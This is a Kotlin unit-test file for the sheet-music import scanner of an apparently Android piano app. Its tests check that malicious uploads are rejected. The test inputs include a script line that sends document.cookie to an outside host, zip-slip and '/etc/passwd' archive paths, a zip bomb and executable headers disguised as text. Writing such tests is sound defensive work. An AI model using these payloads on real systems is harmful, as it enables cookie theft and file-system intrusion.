package com.skyfire.piano

import com.skyfire.piano.data.SafetyScan
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

/** 「导入乐谱」的安全判定的边界：只挡明显的东西，别把正常谱面误伤 */
class SafetyScanTest {

    private fun zipOf(vararg entries: Pair<String, ByteArray>): ByteArray {
        val bos = ByteArrayOutputStream()
        ZipOutputStream(bos).use { z ->
            entries.forEach { (name, data) ->
                z.putNextEntry(ZipEntry(name))
                z.write(data)
                z.closeEntry()
            }
        }
        return bos.toByteArray()
    }

    private fun abc(): ByteArray = (
        "<DontCopyThisLine> 240 3 24 x y\n" +
            "B1 . B3 . C2 . B3 . A4 A5 B1 C2"
        ).toByteArray()

    @Test
    fun normalTextPasses() {
        val v = SafetyScan.check("晴天.txt", abc())
        assertTrue("正常文本谱应该放行：${v.fatal}", v.ok)
    }

    @Test
    fun rejectsUnknownExtension() {
        val v = SafetyScan.check("setup.apk", abc())
        assertNotNull(v.fatal)
    }

    @Test
    fun rejectsEmptyAndHuge() {
        assertNotNull(SafetyScan.check("a.txt", ByteArray(0)).fatal)
        val big = ByteArray((SafetyScan.MAX_FILE + 1).toInt())
        assertNotNull(SafetyScan.check("big.txt", big).fatal)
    }

    @Test
    fun rejectsExecutableDisguisedAsSheet() {
        val elf = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00)
        val v = SafetyScan.check("看起来像谱.txt", elf)
        assertTrue(v.fatal?.contains("可执行") == true)

        val dex = "dex\n035".toByteArray() + ByteArray(16)
        assertNotNull(SafetyScan.check("x.json", dex).fatal)
    }

    @Test
    fun rejectsHtmlScriptSmuggledInText() {
        val bad = ("<html><script>fetch('http://x/'+document.cookie)</script></html>").toByteArray()
        val v = SafetyScan.check("谱面.txt", bad)
        assertTrue(v.fatal?.contains("网页脚本") == true)
    }

    @Test
    fun rejectsZipSlip() {
        val z = zipOf("../evil.txt" to abc())
        val v = SafetyScan.check("pkg.zip", z)
        assertTrue("路径穿越要挡住：${v.fatal}", v.fatal?.contains("可疑路径") == true)
    }

    @Test
    fun rejectsAbsolutePathInZip() {
        assertNotNull(SafetyScan.check("pkg.zip", zipOf("/etc/passwd" to abc())).fatal)
        assertNotNull(SafetyScan.check("pkg.zip", zipOf("C:/x.txt" to abc())).fatal)
    }

    @Test
    fun rejectsEmptyZip() {
        val z = zipOf()
        val v = SafetyScan.check("empty.zip", z)
        assertNotNull(v.fatal)
    }

    @Test
    fun normalZipPasses() {
        val z = zipOf("a/晴天.txt" to abc(), "a/稻香.txt" to abc())
        val v = SafetyScan.check("合集.zip", z)
        assertNull("正常合集不该被拦：${v.fatal}", v.fatal)
    }

    @Test
    fun zipBombRatioRejected() {
        // 8MB 的零字节压成几百字节，压缩比远超 200:1
        val big = ByteArray(10 * 1024 * 1024)
        val z = zipOf("bomb.txt" to big)
        val v = SafetyScan.check("bomb.zip", z)
        assertTrue("压缩炸弹要挡住：${v.fatal}", v.fatal?.contains("炸弹") == true)
    }

    @Test
    fun zipEntryThatIsExecutableIsNoted() {
        val elf = byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00) + abc()
        val z = zipOf("好东西/病毒.txt" to elf, "好东西/晴天.txt" to abc())
        val v = SafetyScan.check("合集.zip", z)
        assertNull("整包本身不算恶意：${v.fatal}", v.fatal)
        assertTrue("要单独点出那条可执行文件", v.notes.any { it.contains("可执行") })
    }

    @Test
    fun allowedExtensionListIsLowercase() {
        assertEquals(SafetyScan.ALLOWED, SafetyScan.ALLOWED.map { it.lowercase() }.toSet())
        assertTrue(SafetyScan.ALLOWED.contains("zip"))
        assertTrue(SafetyScan.ALLOWED.contains("txt"))
    }
}
